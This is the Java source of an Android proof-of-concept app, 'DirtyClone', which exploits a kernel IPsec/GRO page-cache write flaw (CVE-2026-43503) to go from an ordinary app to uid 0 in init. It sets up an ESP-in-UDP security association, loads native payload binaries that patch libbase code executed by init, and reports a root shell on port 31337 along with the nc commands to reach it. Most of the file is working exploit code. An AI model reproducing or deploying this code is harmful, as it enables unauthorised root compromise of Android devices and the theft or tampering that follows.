package com.example.dirtyclone;

import android.app.Activity;
import android.system.Os;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Bundle;
import android.os.Build;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;
import android.util.Log;
import android.view.Gravity;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import com.dirty.clone.Native;

import java.io.ByteArrayOutputStream;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.util.Arrays;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

/**
 * DirtyClone (CVE-2026-43503).
 *
 * An ordinary app creates an ESP-in-UDP SA through the public IpSecManager,
 * GRO coalesces the packets and drops SKBFL_SHARED_FRAG, and ESP then
 * AES-GCM-decrypts one byte at a time into a spliced page-cache page.  That
 * primitive installs a small relay into a cold libbase function and branches
 * to it from ~LogMessage, so init executes the relay.  The interactive client
 * runs from adb (or Termux via the TCP bridge) because SELinux does not let an
 * untrusted app connect to an init-owned socket.
 */
public final class DirtyCloneActivity extends Activity {
    private static final String STATE_OUTPUT = "dirtyclone.output";
    private static final String STATE_START_ENABLED = "dirtyclone.startEnabled";
    private static final String STATE_RESTORE_ENABLED = "dirtyclone.restoreEnabled";
    private static final String STATE_RUN_CONSUMED = "dirtyclone.runConsumed";
    private static final String PREFS = "dirtyclone.state";
    private static final String PREF_ATTEMPT_BOOT_ID = "attempt.bootId";
    private static final long REQUIRED_BOOT_STABLE_MS = 30_000L;
    private static final long MAX_BOOT_WAIT_MS = 120_000L;

    private static final byte[] GRO_KEY = new byte[] {
            0x53,0x48,0x49,0x46,0x54,0x5f,0x4b,0x45,0x59,0x5f,
            0x50,0x4f,0x43,0x21,0x21,0x21,(byte)0xca,(byte)0xfe,(byte)0xba,(byte)0xbe
    };
    private static final byte[] ARM32_AES_KEY = new byte[] {
            0x41,0x42,0x43,0x44,0x45,0x46,0x47,0x48,
            0x49,0x4a,0x4b,0x4c,0x4d,0x4e,0x4f,0x50,
            0x51,0x52,0x53,0x54,0x55,0x56,0x57,0x58,
            0x59,0x5a,0x30,0x31,0x32,0x33,0x34,0x35
    };
    private static final byte[] ARM32_HMAC_KEY = new byte[] {
            0x48,0x4d,0x41,0x43,0x4b,0x45,0x59,0x5f,
            0x46,0x4f,0x52,0x5f,0x44,0x49,0x52,0x54,
            0x59,0x49,0x4e,0x49,0x54,0x5f,0x43,0x42,
            0x43,0x5f,0x4d,0x4f,0x44,0x45,0x21,0x21
    };
    /* Linux 3.10 vendor kernels commonly expose the legacy qcom-authenc
     * transform but accept the GCM packet path without applying it.  Select
     * CBC/HMAC only for that old ARM32 family; newer ARM32 devices retain the
     * GCM path. */
    private static final boolean USE_ARM32_CBC_FALLBACK = true;

    private TextView output;
    private Button startButton;
    private Button restoreButton;
    private volatile Sa heldSa;
    private volatile PowerManager.WakeLock exploitWakeLock;
    private boolean runConsumed;

    private String bootId() {
        try (BufferedReader r = new BufferedReader(
                new FileReader("/proc/sys/kernel/random/boot_id"))) {
            String id = r.readLine();
            return id == null ? null : id.trim();
        } catch (Throwable ignored) {
            return null;
        }
    }

    private boolean attemptAlreadyRecordedForThisBoot() {
        String id = bootId();
        String previous = getSharedPreferences(PREFS, MODE_PRIVATE)
                .getString(PREF_ATTEMPT_BOOT_ID, null);
        return id != null && id.equals(previous);
    }

    private void recordAttemptForThisBoot() {
        String id = bootId();
        if (id != null) {
            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit().putString(PREF_ATTEMPT_BOOT_ID, id).apply();
        }
    }

    @Override public void onCreate(Bundle state) {
        super.onCreate(state);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(24, 24, 24, 24);

        TextView title = new TextView(this);
        title.setText("DirtyClone");
        title.setTextSize(20f);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        TextView sub = new TextView(this);
        sub.setText("CVE-2026-43503 \u2014 untracked app to uid 0 in init");
        sub.setTextSize(12f);
        sub.setGravity(Gravity.CENTER);
        root.addView(sub);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);

        startButton = new Button(this);
        startButton.setText("Run exploit");
        startButton.setOnClickListener(v -> startExploit());
        row.addView(startButton);

        restoreButton = new Button(this);
        restoreButton.setText("Restore");
        restoreButton.setEnabled(false);
        restoreButton.setOnClickListener(v -> restore());
        row.addView(restoreButton);

        Button probeButton = new Button(this);
        probeButton.setText("CBC probe");
        probeButton.setOnClickListener(v -> runCbcProbe());
        row.addView(probeButton);

        Button groProbeButton = new Button(this);
        groProbeButton.setText("GRO probe");
        groProbeButton.setOnClickListener(v -> runGroProbe());
        row.addView(groProbeButton);
        root.addView(row);

        output = new TextView(this);
        output.setTextIsSelectable(true);
        output.setTextSize(11f);
        ScrollView scroll = new ScrollView(this);
        scroll.addView(output);
        root.addView(scroll, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);

        runConsumed = attemptAlreadyRecordedForThisBoot();

        if (state != null && state.containsKey(STATE_OUTPUT)) {
            output.setText(state.getString(STATE_OUTPUT, ""));
            runConsumed |= state.getBoolean(STATE_RUN_CONSUMED, false);
            startButton.setEnabled(!runConsumed && state.getBoolean(STATE_START_ENABLED, true));
            restoreButton.setEnabled(state.getBoolean(STATE_RESTORE_ENABLED, false));
        } else {
            report("Ready.\n");
        }

        if (getIntent() != null && getIntent().getBooleanExtra("autorun", false)) {
            getIntent().removeExtra("autorun");
            root.post(this::startExploit);
        }
        if (getIntent() != null && getIntent().getBooleanExtra("restore", false)) {
            root.post(this::restore);
        }
    }

    @Override protected void onSaveInstanceState(Bundle outState) {
        outState.putString(STATE_OUTPUT, output == null ? "" : output.getText().toString());
        outState.putBoolean(STATE_START_ENABLED, startButton == null || startButton.isEnabled());
        outState.putBoolean(STATE_RESTORE_ENABLED, restoreButton != null && restoreButton.isEnabled());
        outState.putBoolean(STATE_RUN_CONSUMED, runConsumed);
        super.onSaveInstanceState(outState);
    }

    @Override protected void onNewIntent(android.content.Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent.getBooleanExtra("restore", false)) {
            restore();
        } else if (intent.getBooleanExtra("autorun", false)) {
            startExploit();
        }
    }

    private byte[] readCore() throws Exception {
        String asset = "armeabi-v7a".equals(Build.SUPPORTED_ABIS[0])
                ? "dc_payload_core_arm32.bin" : "dc_payload_core.bin";
        try (InputStream in = getAssets().open(asset)) {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] b = new byte[2048];
            for (int n; (n = in.read(b)) != -1; ) out.write(b, 0, n);
            return out.toByteArray();
        }
    }

    private boolean useArm32CbcFallback() {
        if (!"armeabi-v7a".equals(Build.SUPPORTED_ABIS[0])
                || !USE_ARM32_CBC_FALLBACK) return false;
        try {
            String release = Os.uname().release;
            return release != null && release.startsWith("3.10.");
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static final class Sa implements AutoCloseable {
        IpSecTransform transform;
        IpSecManager.UdpEncapsulationSocket encap;
        IpSecManager.SecurityParameterIndex spi;
        int senderPort;
        byte[] keyMaterial;
        public void close() {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encap != null) encap.close(); } catch (Throwable ignored) {}
        }
    }

    private Sa newSa() throws Exception {
        return newSa(useArm32CbcFallback());
    }

    private Sa newSa(boolean forceCbc) throws Exception {
        IpSecManager ipsec = (IpSecManager) getSystemService(IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");
        Sa sa = new Sa();
        sa.encap = ipsec.openUdpEncapsulationSocket();
        InetAddress lo = InetAddress.getByName("127.0.0.1");
        sa.spi = ipsec.allocateSecurityParameterIndex(lo);
        int senderPort;
        try (DatagramSocket s = new DatagramSocket()) {
            senderPort = s.getLocalPort();
        }
        sa.senderPort = senderPort;
        IpSecTransform.Builder builder = new IpSecTransform.Builder(this);
        if (forceCbc) {
            /* The legacy 3.10 XFRM path used by the original ARM32 runner
             * accepts encryption-only CBC packets. Authentication changes
             * the ESP length/profile and is rejected before decrypt on this
             * family, so pass only the AES key to native code. */
            sa.keyMaterial = ARM32_AES_KEY.clone();
            builder.setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC,
                    ARM32_AES_KEY));
        } else {
            builder.setAuthenticatedEncryption(new IpSecAlgorithm(
                    IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128));
            sa.keyMaterial = new byte[0];
        }
        sa.transform = builder.setIpv4Encapsulation(sa.encap, sa.senderPort)
                .buildTransportModeTransform(lo, sa.spi);
        return sa;
    }

    private void runGroProbe() {
        new Thread(() -> {
            File probe = null;
            Sa sa = null;
            try {
                probe = File.createTempFile("dirtyclone_gro_", ".bin", getCacheDir());
                byte[] page = new byte[4096];
                page[0] = 0x41;
                try (FileOutputStream out = new FileOutputStream(probe)) {
                    out.write(page);
                    out.getFD().sync();
                }
                if (!probe.setReadOnly()) throw new IllegalStateException("probe file read-only failed");
                /* Force the original authenticated GCM profile even on the
                 * legacy ARM32 device; this is the CVE-2026-43503 primitive
                 * itself, kept separate from the CBC compatibility probe. */
                sa = newSa(false);
                String nativeResult = Native.nativeGroProbe(
                        sa.encap.getPort(), sa.senderPort, sa.spi.getSpi(),
                        probe.getAbsolutePath(), 0, 0x42, 1);
                int actual;
                try (FileInputStream in = new FileInputStream(probe)) {
                    actual = in.read();
                }
                report("GRO probe: " + nativeResult + " file="
                        + (actual == 0x42 ? "UPDATED" : String.format("0x%02x", actual)) + "\n");
            } catch (Throwable t) {
                report("GRO probe error: " + t + "\n");
            } finally {
                if (sa != null) sa.close();
                if (probe != null && probe.exists() && !probe.delete())
                    report("GRO probe cleanup failed\n");
            }
        }, "DirtyClone-gro-probe").start();
    }

    private void runCbcProbe() {
        if (!useArm32CbcFallback()) {
            report("CBC probe is enabled only for the ARM32 3.10 profile.\n");
            return;
        }
        new Thread(() -> {
            File probe = null;
            Sa sa = null;
            try {
                byte[] expected = new byte[] {
                        0x04,(byte)0xd2,0x04,(byte)0xd3,0x00,0x0e,0x00,0x00,
                        'D','C','T','E','S','T',0x00,17
                };
                Cipher aes = Cipher.getInstance("AES/ECB/NoPadding");
                aes.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(ARM32_AES_KEY, "AES"));
                byte[] original = aes.doFinal(expected);
                probe = File.createTempFile("dirtyclone_cbc_", ".bin", getCacheDir());
                try (FileOutputStream out = new FileOutputStream(probe)) {
                    out.write(original);
                    out.getFD().sync();
                }
                if (!probe.setReadOnly()) throw new IllegalStateException("probe file read-only failed");
                sa = newSa();
                String nativeResult = Native.nativeCbcProbe(
                        sa.encap.getPort(), sa.senderPort, sa.spi.getSpi(),
                        probe.getAbsolutePath(), 0, 1);
                byte[] actual = new byte[16];
                try (FileInputStream in = new FileInputStream(probe)) {
                    int at = 0;
                    while (at < actual.length) {
                        int n = in.read(actual, at, actual.length - at);
                        if (n < 0) break;
                        at += n;
                    }
                }
                report("CBC probe: " + nativeResult + " file="
                        + (Arrays.equals(actual, expected) ? "UPDATED" : "UNCHANGED") + "\n");
            } catch (Throwable t) {
                report("CBC probe error: " + t + "\n");
            } finally {
                if (sa != null) sa.close();
                if (probe != null && probe.exists() && !probe.delete())
                    report("CBC probe cleanup failed\n");
            }
        }, "DirtyClone-cbc-probe").start();
    }

    private void acquireExploitWakeLock() {
        PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
        if (pm == null) return;
        PowerManager.WakeLock old = exploitWakeLock;
        if (old != null && old.isHeld()) return;
        PowerManager.WakeLock lock = pm.newWakeLock(
                PowerManager.PARTIAL_WAKE_LOCK, "DirtyClone:exploit");
        lock.setReferenceCounted(false);
        lock.acquire();
        exploitWakeLock = lock;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
    }

    private void releaseExploitWakeLock() {
        PowerManager.WakeLock lock = exploitWakeLock;
        exploitWakeLock = null;
        if (lock != null) {
            try { if (lock.isHeld()) lock.release(); } catch (Throwable ignored) {}
        }
        Runnable clearScreenFlag = () -> {
            try {
                getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            } catch (Throwable ignored) {}
        };
        if (Looper.myLooper() == Looper.getMainLooper()) {
            clearScreenFlag.run();
        } else {
            runOnUiThread(clearScreenFlag);
        }
    }

    private boolean bootCompleted() {
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(new String[] {"/system/bin/getprop", "sys.boot_completed"});
            try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                String value = r.readLine();
                return "1".equals(value == null ? "" : value.trim());
            } finally {
                if (p != null) p.destroy();
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    private void waitForDeviceSettle() throws InterruptedException {
        boolean reported = false;
        long stableSince = -1L;
        final long waitStarted = SystemClock.elapsedRealtime();
        for (;;) {
            long elapsed = SystemClock.elapsedRealtime();
            long waited = elapsed - waitStarted;
            if (bootCompleted()) {
                if (stableSince < 0L) stableSince = elapsed;
                if (elapsed - stableSince >= REQUIRED_BOOT_STABLE_MS) return;
            } else {
                stableSince = -1L;
            }
            if (!reported) {
                report("Waiting for boot settle (up to "
                        + (MAX_BOOT_WAIT_MS / 1000) + "s)...\n");
                reported = true;
            }
            if (waited >= MAX_BOOT_WAIT_MS) {
                throw new IllegalStateException("device did not reach boot completion");
            }
            Thread.sleep(1000L);
        }
    }

    private void startExploit() {
        if (runConsumed) {
            report("\nThis boot has already had one DirtyClone attempt; reboot before trying again.\n");
            return;
        }
        runConsumed = true;
        acquireExploitWakeLock();
        startButton.setEnabled(false);
        report("\n--- DirtyClone run ---\n");
        new Thread(() -> {
            boolean live = false;
            boolean attemptCommitted = false;
            try {
                waitForDeviceSettle();
                recordAttemptForThisBoot();
                attemptCommitted = true;
                Sa previous = heldSa;
                heldSa = null;
                if (previous != null) previous.close();
                byte[] core = readCore();
                Sa sa = newSa();
                boolean retainSa = false;
                try {
                    report("SA spi=" + Integer.toHexString(sa.spi.getSpi())
                            + " port=" + sa.encap.getPort() + "\n");
                    String out = Native.nativeGroRelay(
                            sa.encap.getPort(), sa.senderPort, sa.spi.getSpi(), core,
                            sa.keyMaterial, 1);
                    report(out + "\n");
                    live = out != null && out.contains("entry LIVE");
                    if (out != null && (out.contains("entry LIVE")
                            || out.contains("entry WAIT_TIMEOUT"))) {
                        /*
                         * Do not write the live libbase page back in place.
                         * init may still execute from that shared page while
                         * the bytewise GRO restore is running. A reboot is the
                         * cleanup boundary for this transient page-cache patch.
                         */
                        report("in-place restore disabled; reboot to clear the transient patch\n");
                    }
                } finally {
                    if (!retainSa) sa.close();
                }
            } catch (Throwable t) {
                report("ERROR: " + t + "\n");
                Log.e("DirtyClone", "run failed", t);
            } finally {
                releaseExploitWakeLock();
            }
            final boolean ok = live;
            final boolean retryable = !attemptCommitted;
            runOnUiThread(() -> {
                if (retryable) {
                    runConsumed = false;
                    startButton.setEnabled(true);
                    report("\nPreflight did not complete; no exploit attempt was recorded. "
                            + "You can retry without reboot.\n");
                } else {
                    startButton.setEnabled(false);
                }
                restoreButton.setEnabled(false);
                if (ok) {
                    report("\nPayload is live; in-place restore is disabled for stability. Reboot to clear the transient page-cache patch.\n"
                            + "Root shell is listening on 127.0.0.1:31337 (uid 0, u:r:shell:s0).\n"
                            + "  Termux:  toybox nc 127.0.0.1 31337\n"
                            + "  adb:     adb shell 'toybox nc 127.0.0.1 31337'\n");
                }
            });
        }, "dirtyclone").start();
    }

    private void restore() {
        restoreButton.setEnabled(false);
        report("\nIn-place restore is disabled for stability. Reboot the device to clear the transient page-cache patch.\n");
    }

    @Override protected void onDestroy() {
        releaseExploitWakeLock();
        Sa previous = heldSa;
        heldSa = null;
        if (previous != null) previous.close();
        super.onDestroy();
    }

    void report(String message) {
        Log.i("DirtyClone", message == null ? "" : message);
        runOnUiThread(() -> output.append(message == null ? "" : message));
    }
}
